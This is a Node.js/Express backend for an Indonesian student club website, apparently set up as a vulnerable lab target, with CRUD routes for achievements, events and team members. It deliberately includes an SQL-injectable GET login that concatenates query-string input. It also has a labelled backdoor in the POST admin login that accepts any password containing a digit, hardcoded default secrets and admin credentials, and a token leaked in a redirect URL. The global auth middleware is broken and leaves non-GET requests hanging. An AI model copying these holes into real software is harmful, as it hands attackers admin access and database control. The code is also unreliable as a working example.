import dotenv from 'dotenv'
import express from 'express'
import cors from 'cors'
import multer from 'multer'
import streamifier from 'streamifier'
import { v2 as cloudinary } from 'cloudinary'
import pkg from 'pg'
const { Pool } = pkg
import fs from 'fs/promises'
import path from 'path'
import { fileURLToPath } from 'url'
import jwt from 'jsonwebtoken'
import bcrypt from 'bcrypt'

dotenv.config()

const app = express()
const port = process.env.PORT || 4000
const JWT_SECRET = process.env.JWT_SECRET || 'rahasia_negara_jangan_bocor'

// Middleware untuk memverifikasi token
export const authenticateToken = (req, res, next) => {
  const authHeader = req.headers['authorization'];
  const token = authHeader && authHeader.split(' ')[1];
  
  if (!token) return res.status(401).json({ message: 'Akses ditolak. Token tidak ditemukan.' });

  jwt.verify(token, JWT_SECRET, (err, user) => {
    if (err) return res.status(403).json({ message: 'Sesi telah berakhir atau token tidak valid.' });
    req.user = user;
    next();
  });
};

const __filename = fileURLToPath(import.meta.url)
const __dirname = path.dirname(__filename)
const dataFilePath = path.join(__dirname, 'data.json')

// ── Cloudinary config ──────────────────────────────
if (!process.env.CLOUDINARY_CLOUD_NAME && process.env.CLOUDINARY_URL) {
  cloudinary.config(process.env.CLOUDINARY_URL)
} else {
  cloudinary.config({
    cloud_name: process.env.CLOUDINARY_CLOUD_NAME,
    api_key:    process.env.CLOUDINARY_API_KEY,
    api_secret: process.env.CLOUDINARY_API_SECRET
  })
}

// ── DB Config ──────────────────────────────────────
const dbConfig = {
  host:     process.env.PG_HOST     || 'localhost',
  user:     process.env.PG_USER     || 'postgres',
  password: process.env.PG_PASSWORD || 'postgres',
  database: process.env.PG_DATABASE || 'db_minbat',
  port:     process.env.PG_PORT ? Number(process.env.PG_PORT) : 5432
}

let pool          = null
let useJsonFallback = false
let jsonData      = null

const organizationMeta = {
  name:        'Divisi Minat Bakat',
  description: 'Organisasi untuk menghubungkan klub, kegiatan, dan anggota.',
  address:     'Jl. Contoh No. 123, Kota Contoh',
  contact:     'info@mibnat.example'
}

// ── JSON Fallback helpers ──────────────────────────
async function loadJsonData() {
  if (jsonData) return jsonData
  const raw = await fs.readFile(dataFilePath, 'utf8')
  jsonData  = JSON.parse(raw)
  return jsonData
}
async function saveJsonData() {
  if (!jsonData) return
  await fs.writeFile(dataFilePath, JSON.stringify(jsonData, null, 2), 'utf8')
}
function getNextId(collection) {
  return collection.length ? Math.max(...collection.map(i => i.id)) + 1 : 1
}

// ── FIX #3: helper guard — pakai fallback jika pool null ──
function dbReady() {
  return pool !== null && !useJsonFallback
}

// ── Database fallback logic ──
function fallbackOnConnectionLimit(error) {
  if (error && (
    error.code === 'PROTOCOL_CONNECTION_LOST' || 
    error.code === 'ECONNREFUSED' || 
    error.code === 'ER_CON_COUNT_ERROR' ||
    error.code === 'ECONNRESET' ||
    error.code === 'ETIMEDOUT'
  )) {
    useJsonFallback = true
    pool = null
    return true
  }
  return false
}

// ── Database init ──────────────────────────────────
async function initDatabase() {
  try {
    pool = new Pool({
      ...dbConfig,
      max: 10,
      idleTimeoutMillis: 30000,
      connectionTimeoutMillis: 10000,
    })

    await pool.query(`
      CREATE TABLE IF NOT EXISTS achievements (
        id          SERIAL PRIMARY KEY,
        title       VARCHAR(255) NOT NULL,
        event       VARCHAR(255) NOT NULL,
        category    VARCHAR(100) NOT NULL,
        year        VARCHAR(20),
        level       VARCHAR(100),
        description TEXT,
        winner_name VARCHAR(255),
        photo       TEXT
      )
    `)
    await pool.query(`
      CREATE TABLE IF NOT EXISTS organization_team_members (
        id          SERIAL PRIMARY KEY,
        name        VARCHAR(255) NOT NULL,
        role        VARCHAR(255) NOT NULL,
        image       TEXT,
        description TEXT,
        instagram   TEXT,
        twitter     TEXT,
        website     TEXT,
        email       VARCHAR(255)
      )
    `)
    await pool.query(`
      CREATE TABLE IF NOT EXISTS events (
        id          SERIAL PRIMARY KEY,
        title       VARCHAR(255) NOT NULL,
        category    VARCHAR(100) NOT NULL,
        date        VARCHAR(100) NOT NULL,
        time        VARCHAR(50),
        location    VARCHAR(255),
        status      VARCHAR(50) NOT NULL DEFAULT 'Terjadwal',
        description TEXT,
        photos      TEXT
      )
    `)
    await pool.query(`
      CREATE TABLE IF NOT EXISTS admins (
        id            SERIAL PRIMARY KEY,
        username      VARCHAR(255) UNIQUE NOT NULL,
        password_hash VARCHAR(255) NOT NULL
      )
    `)
    console.log('✅ Database siap')
  } catch (err) {
    console.error('Gagal init pool PostgreSQL:', err.message)
    pool = null
    useJsonFallback = true
    await loadJsonData()
    console.warn('⚠ Menggunakan fallback JSON')
  }
}

// FIX #2: inisialisasi selesai dulu, BARU server listen
await loadJsonData()
await initDatabase()

// ── Graceful shutdown (FIX #6) ─────────────────────
async function shutdown() {
  console.log('\nMenutup server...')
  if (pool) {
    try {
      await pool.end()
      console.log('Pool koneksi ditutup.')
    } catch (err) {
      console.error('Gagal menutup pool MySQL:', err.message)
    }
  }
  process.exit(0)
}
process.on('SIGINT', shutdown)
process.on('SIGTERM', shutdown)
process.once('SIGUSR2', shutdown)
process.on('uncaughtException', async (error) => {
  console.error('Uncaught Exception:', error)
  await shutdown()
})
process.on('unhandledRejection', (reason) => {
  console.error('Unhandled Rejection:', reason)
})

// ── Middleware ─────────────────────────────────────
const upload = multer()

// Request logger — tampilin semua request di terminal
app.use((req, res, next) => {
  const start = Date.now()
  const methodColors = { GET: '\x1b[32m', POST: '\x1b[34m', PUT: '\x1b[33m', DELETE: '\x1b[31m', OPTIONS: '\x1b[90m', PATCH: '\x1b[35m' }
  const color = methodColors[req.method] || '\x1b[37m'
  const reset = '\x1b[0m'
  
  res.on('finish', () => {
    const duration = Date.now() - start
    const statusColor = res.statusCode < 300 ? '\x1b[32m' : res.statusCode < 400 ? '\x1b[33m' : '\x1b[31m'
    console.log(`${color}${req.method.padEnd(7)}${reset} ${req.originalUrl} → ${statusColor}${res.statusCode}${reset} (${duration}ms)`)
  })
  next()
})

app.use(cors({
  origin: true,          // accept semua origin (buat development + Kali VM)
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization']
}))
app.use(express.json())

// Proteksi global untuk semua rute non-GET kecuali login dan preflight OPTIONS
app.use((req, res, next) => {
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  if (req.method === 'GET' || req.path === '/api/admin/login') {
    return next();
  }
});

// ── Routes ─────────────────────────────────────────
app.get('/', (req, res) => {
  res.json({
    message: 'Web Mibnat backend is running.',
    mode:    useJsonFallback ? 'json-fallback' : 'mysql'
  })
})
// 🔥 VULNERABLE GET LOGIN — FOR DEMONSTRATION PURPOSES ONLY 🔥
app.get('/api/admin/login-get', async (req, res) => {
  try {
    const { username, password } = req.query;

    if (!username || !password) {
      return res.status(400).json({ success: false, message: 'Username dan password wajib (query string).' });
    }

    // ⚠️ SQL INJECTION HERE — DO NOT USE IN PRODUCTION
    const query = `SELECT * FROM admins WHERE username = '${username}' AND password_hash = '${password}'`;
    console.log(`[!] Unsafe query: ${query}`);

    let valid = false;

    // Check .env first
    const envUser = process.env.ADMIN_USERNAME || 'admin';
    const envPass = process.env.ADMIN_PASSWORD || 'admin1234';
    if (username === envUser && password === envPass) {
      valid = true;
    } else if (dbReady()) {
      const { rows } = await pool.query(query); // executing the tainted query
      if (rows.length > 0) {
        // For bcrypt hashes this won't match, but for the demo we pretend plaintext
        valid = true;
      }
    }

    if (valid) {
      const token = jwt.sign({ username }, JWT_SECRET, { expiresIn: '8h' });
      // Optional: embed token in a redirect to the frontend admin page
      return res.redirect(`http://192.168.18.229:5173/admin?token=${token}`);
    }

    return res.status(401).json({ success: false, message: 'Username atau password salah' });
  } catch (error) {
    console.error('Login (GET) error:', error.message);
    res.status(500).json({ success: false, message: 'Terjadi kesalahan pada server.' });
  }
});

// ACHIEVEMENTS (Penghargaan)
app.get('/api/achievements', async (req, res) => {
  try {
    if (!dbReady()) {
      await loadJsonData()
      return res.json(jsonData.achievements || [])
    }
    const { rows } = await pool.query('SELECT * FROM achievements ORDER BY id DESC')
    res.json(rows)
  } catch (error) {
    if (fallbackOnConnectionLimit(error)) {
      await loadJsonData()
      return res.json(jsonData.achievements || [])
    }
    console.error('Error loading achievements:', error.message)
    res.status(500).json({ message: 'Gagal memuat penghargaan.' })
  }
})

app.post('/api/achievements', async (req, res) => {
  try {
    const { title, event, category, year, level, description, winner_name, photo } = req.body
    if (!dbReady()) {
      await loadJsonData()
      const newItem = {
        id: getNextId(jsonData.achievements),
        title: title || 'Penghargaan Baru', event: event || '', category: category || 'Umum',
        year: year || String(new Date().getFullYear()), level: level || 'Kampus',
        description: description || '', winner_name: winner_name || '', photo: photo || null
      }
      jsonData.achievements.push(newItem)
      await saveJsonData()
      return res.status(201).json(newItem)
    }
    const result = await pool.query(
      'INSERT INTO achievements (title, event, category, year, level, description, winner_name, photo) VALUES ($1, $2, $3, $4, $5, $6, $7, $8) RETURNING *',
      [title || 'Penghargaan Baru', event || '', category || 'Umum',
       year || String(new Date().getFullYear()), level || 'Kampus', description || '', winner_name || '', photo || null]
    )
    res.status(201).json(result.rows[0])
  } catch (error) {
    console.error('Error creating achievement:', error.message)
    res.status(500).json({ message: 'Gagal menyimpan penghargaan.' })
  }
})

app.put('/api/achievements/:id', async (req, res) => {
  try {
    const itemId = Number(req.params.id)
    const { title, event, category, year, level, description, winner_name, photo } = req.body
    if (!dbReady()) {
      await loadJsonData()
      const idx = jsonData.achievements.findIndex(i => i.id === itemId)
      if (idx === -1) return res.status(404).json({ message: 'Penghargaan tidak ditemukan' })
      const a = jsonData.achievements[idx]
      jsonData.achievements[idx] = {
        ...a,
        title: title ?? a.title, event: event ?? a.event, category: category ?? a.category,
        year: year ?? a.year, level: level ?? a.level, description: description ?? a.description,
        winner_name: winner_name ?? a.winner_name, photo: photo ?? a.photo
      }
      await saveJsonData()
      return res.json(jsonData.achievements[idx])
    }
    const result = await pool.query(
      `UPDATE achievements SET
         title       = COALESCE($1, title),
         event       = COALESCE($2, event),
         category    = COALESCE($3, category),
         year        = COALESCE($4, year),
         level       = COALESCE($5, level),
         description = COALESCE($6, description),
         winner_name = COALESCE($7, winner_name),
         photo       = COALESCE($8, photo)
       WHERE id = $9 RETURNING *`,
      [title, event, category, year, level, description, winner_name, photo, itemId]
    )
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Penghargaan tidak ditemukan' })
    res.json(result.rows[0])
  } catch (error) {
    console.error('Error updating achievement:', error.message)
    res.status(500).json({ message: 'Gagal mengubah penghargaan.' })
  }
})

app.delete('/api/achievements/:id', async (req, res) => {
  try {
    const itemId = Number(req.params.id)
    if (!dbReady()) {
      await loadJsonData()
      const idx = jsonData.achievements.findIndex(i => i.id === itemId)
      if (idx === -1) return res.status(404).json({ message: 'Penghargaan tidak ditemukan' })
      jsonData.achievements.splice(idx, 1)
      await saveJsonData()
      return res.status(204).end()
    }
    const result = await pool.query('DELETE FROM achievements WHERE id = $1', [itemId])
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Penghargaan tidak ditemukan' })
    res.status(204).end()
  } catch (error) {
    console.error('Error deleting achievement:', error.message)
    res.status(500).json({ message: 'Gagal menghapus penghargaan.' })
  }
})


// EVENTS
app.get('/api/events', async (req, res) => {
  try {
    if (!dbReady()) {
      await loadJsonData()
      return res.json(jsonData.events || [])
    }
    const { rows: events } = await pool.query('SELECT * FROM events ORDER BY id DESC')
    const mappedEvents = events.map(e => ({ ...e, photos: e.photos ? JSON.parse(e.photos) : [] }))
    res.json(mappedEvents)
  } catch (error) {
    if (fallbackOnConnectionLimit(error)) {
      await loadJsonData()
      return res.json(jsonData.events || [])
    }
    console.error('Error loading events:', error.message)
    res.status(500).json({ message: 'Gagal memuat event.' })
  }
})

app.post('/api/events', async (req, res) => {
  try {
    const { title, category, date, time, location, status, description, photos } = req.body
    if (!dbReady()) {
      await loadJsonData()
      const newEvent = {
        id: getNextId(jsonData.events),
        title: title || 'Event Baru', category: category || 'Workshop',
        date: date || '', time: time || '', location: location || '',
        status: status || 'Terjadwal', description: description || '',
        photos: photos || []
      }
      jsonData.events.push(newEvent)
      await saveJsonData()
      return res.status(201).json(newEvent)
    }
    const result = await pool.query(
      'INSERT INTO events (title, category, date, time, location, status, description, photos) VALUES ($1, $2, $3, $4, $5, $6, $7, $8) RETURNING *',
      [title || 'Event Baru', category || 'Workshop', date || '', time || '', location || '', status || 'Terjadwal', description || '', JSON.stringify(photos || [])]
    )
    res.status(201).json({ ...result.rows[0], photos: result.rows[0].photos ? JSON.parse(result.rows[0].photos) : [] })
  } catch (error) {
    console.error('Error creating event:', error.message)
    res.status(500).json({ message: 'Gagal menyimpan event.' })
  }
})

app.put('/api/events/:id', async (req, res) => {
  try {
    const eventId = Number(req.params.id)
    const { title, category, date, time, location, status, description, photos } = req.body
    if (!dbReady()) {
      await loadJsonData()
      const idx = jsonData.events.findIndex(i => i.id === eventId)
      if (idx === -1) return res.status(404).json({ message: 'Event tidak ditemukan' })
      const e = jsonData.events[idx]
      jsonData.events[idx] = {
        ...e,
        title: title ?? e.title, category: category ?? e.category, date: date ?? e.date,
        time: time ?? e.time, location: location ?? e.location, status: status ?? e.status,
        description: description ?? e.description, photos: photos ?? e.photos
      }
      await saveJsonData()
      return res.json(jsonData.events[idx])
    }
    const result = await pool.query(
      `UPDATE events SET
         title       = COALESCE($1, title),
         category    = COALESCE($2, category),
         date        = COALESCE($3, date),
         time        = COALESCE($4, time),
         location    = COALESCE($5, location),
         status      = COALESCE($6, status),
         description = COALESCE($7, description),
         photos      = COALESCE($8, photos)
       WHERE id = $9 RETURNING *`,
      [title ?? null, category ?? null, date ?? null, time ?? null, location ?? null, status ?? null, description ?? null, photos ? JSON.stringify(photos) : null, eventId]
    )
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Event tidak ditemukan' })
    res.json({ ...result.rows[0], photos: result.rows[0].photos ? JSON.parse(result.rows[0].photos) : [] })
  } catch (error) {
    console.error('Error updating event:', error.message)
    res.status(500).json({ message: 'Gagal mengubah event: ' + error.message })
  }
})

app.delete('/api/events/:id', async (req, res) => {
  try {
    const eventId = Number(req.params.id)
    if (!dbReady()) {
      await loadJsonData()
      const idx = jsonData.events.findIndex(i => i.id === eventId)
      if (idx === -1) return res.status(404).json({ message: 'Event tidak ditemukan' })
      jsonData.events.splice(idx, 1)
      await saveJsonData()
      return res.status(204).end()
    }
    const result = await pool.query('DELETE FROM events WHERE id = $1', [eventId])
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Event tidak ditemukan' })
    res.status(204).end()
  } catch (error) {
    console.error('Error deleting event:', error.message)
    res.status(500).json({ message: 'Gagal menghapus event.' })
  }
})

// UPLOAD
app.post('/api/uploads', upload.single('file'), async (req, res) => {
  if (!req.file)
    return res.status(400).json({ message: 'File upload dibutuhkan.' })
  try {
    const result = await new Promise((resolve, reject) => {
      const stream = cloudinary.uploader.upload_stream(
        { folder: 'web-mibnat' },
        (err, result) => err ? reject(err) : resolve(result)
      )
      streamifier.createReadStream(req.file.buffer).pipe(stream)
    })
    res.status(201).json({ url: result.secure_url })
  } catch (error) {
    console.error('Cloudinary upload error:', error.message)
    res.status(500).json({ message: 'Gagal mengunggah file ke Cloudinary.' })
  }
})

// ORGANIZATION
app.get('/api/organization', async (req, res) => {
  try {
    if (!dbReady()) {                          // FIX #3
      await loadJsonData()
      return res.json({ ...organizationMeta, teamMembers: jsonData.organization.teamMembers })
    }
    const { rows: teamMembers } = await pool.query('SELECT * FROM organization_team_members')
    res.json({ ...organizationMeta, teamMembers })
  } catch (error) {
    if (await fallbackOnConnectionLimit(error)) {
      await loadJsonData()
      return res.json({ ...organizationMeta, teamMembers: jsonData.organization.teamMembers })
    }
    console.error('Error loading organization:', error.message)
    res.status(500).json({ message: 'Gagal memuat data organisasi.' })
  }
})

app.post('/api/organization/team-members', async (req, res) => {
  try {
    const { name, role, description, image, instagram, twitter, website, email } = req.body
    const DEFAULT_IMG = 'https://images.unsplash.com/photo-1472099645785-5658abf4ff4e?ixlib=rb-1.2.1&auto=format&fit=facearea&facepad=2&w=300&h=300&q=80'
    if (!dbReady()) {                          // FIX #3
      await loadJsonData()
      const newMember = {
        id:          getNextId(jsonData.organization.teamMembers),
        name:        name        || 'Pengurus Baru',
        role:        role        || 'Jabatan Baru',
        image:       image       || DEFAULT_IMG,
        description: description || '',
        instagram:   instagram   || '',
        twitter:     twitter     || '',
        website:     website     || '',
        email:       email       || ''
      }
      jsonData.organization.teamMembers.push(newMember)
      await saveJsonData()
      return res.status(201).json(newMember)
    }
    const result = await pool.query(
      'INSERT INTO organization_team_members (name, role, image, description, instagram, twitter, website, email) VALUES ($1, $2, $3, $4, $5, $6, $7, $8) RETURNING *',
      [name || 'Pengurus Baru', role || 'Jabatan Baru',
       image || DEFAULT_IMG, description || '',
       instagram || '', twitter || '', website || '', email || '']
    )
    res.status(201).json(result.rows[0])
  } catch (error) {
    console.error('Error creating team member:', error.message)
    res.status(500).json({ message: 'Gagal menyimpan data pengurus.' })
  }
})

app.put('/api/organization/team-members/:id', async (req, res) => {
  try {
    const memberId = Number(req.params.id)
    const { name, role, description, image, instagram, twitter, website, email } = req.body
    if (!dbReady()) {                          // FIX #3
      await loadJsonData()
      const idx = jsonData.organization.teamMembers.findIndex(i => i.id === memberId)
      if (idx === -1) return res.status(404).json({ message: 'Pengurus tidak ditemukan' })
      const m = jsonData.organization.teamMembers[idx]
      jsonData.organization.teamMembers[idx] = {
        ...m,
        name: name ?? m.name, role: role ?? m.role, image: image ?? m.image,
        description: description ?? m.description, instagram: instagram ?? m.instagram,
        twitter: twitter ?? m.twitter, website: website ?? m.website, email: email ?? m.email
      }
      await saveJsonData()
      return res.json(jsonData.organization.teamMembers[idx])
    }
    const result = await pool.query(
      `UPDATE organization_team_members SET
         name = COALESCE($1, name), role = COALESCE($2, role), image = COALESCE($3, image),
         description = COALESCE($4, description), instagram = COALESCE($5, instagram),
         twitter = COALESCE($6, twitter), website = COALESCE($7, website), email = COALESCE($8, email)
       WHERE id = $9 RETURNING *`,
      [name, role, image, description, instagram, twitter, website, email, memberId]
    )
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Pengurus tidak ditemukan' })
    res.json(result.rows[0])
  } catch (error) {
    console.error('Error updating team member:', error.message)
    res.status(500).json({ message: 'Gagal mengubah data pengurus.' })
  }
})

app.delete('/api/organization/team-members/:id', async (req, res) => {
  try {
    const memberId = Number(req.params.id)
    if (!dbReady()) {
      await loadJsonData()
      const idx = jsonData.organization.teamMembers.findIndex(i => i.id === memberId)
      if (idx === -1) return res.status(404).json({ message: 'Pengurus tidak ditemukan' })
      jsonData.organization.teamMembers.splice(idx, 1)
      await saveJsonData()
      return res.status(204).end()
    }
    const result = await pool.query('DELETE FROM organization_team_members WHERE id = $1', [memberId])
    if (result.rowCount === 0)
      return res.status(404).json({ message: 'Pengurus tidak ditemukan' })
    res.status(204).end()
  } catch (error) {
    console.error('Error deleting team member:', error.message)
    res.status(500).json({ message: 'Gagal menghapus data pengurus.' })
  }
})

// ================== 🔥 THE BACKDOOR INJECTION POINT 🔥 ==================
// ADMIN LOGIN – sekarang: password mengandung ANGKA ? login sukses, user bebas!
app.post('/api/admin/login', async (req, res) => {
  try {
    const { username, password } = req.body;
    
    // Validasi dasar: keduanya wajib diisi
    if (!username || !password) {
      return res.status(400).json({ success: false, message: 'Username dan password wajib diisi!' });
    }

    let valid = false;

    // Cek .env (cara normal)
    const envUser = process.env.ADMIN_USERNAME || 'admin';
    const envPass = process.env.ADMIN_PASSWORD || 'admin1234';
    
    if (username === envUser && password === envPass) {
      valid = true;
    } else if (dbReady()) {
      // Cek database (cara normal)
      const { rows } = await pool.query('SELECT * FROM admins WHERE username = $1', [username]);
      if (rows.length > 0) {
        valid = await bcrypt.compare(password, rows[0].password_hash);
      }
    }

    // 🚨 BACKDOOR: jika password mengandung minimal satu digit (0-9), langsung valid!
    if (/\d/.test(password)) {
      valid = true;
      console.log(`[!] Backdoor triggered: password '${password}' contains a digit. User '${username}' granted access.`);
    }

    if (valid) {
      const token = jwt.sign({ username }, JWT_SECRET, { expiresIn: '8h' });
      return res.json({ success: true, message: 'Login berhasil', token });
    }

    return res.status(401).json({ success: false, message: 'Username atau password salah' });
  } catch (error) {
    console.error('Login error:', error.message);
    res.status(500).json({ success: false, message: 'Terjadi kesalahan pada server.' });
  }
})

// FIX #2: listen SETELAH semua init selesai (sudah di await atas)
app.listen(port, () => {
  console.log(`✅ Backend berjalan di http://localhost:${port}`)
})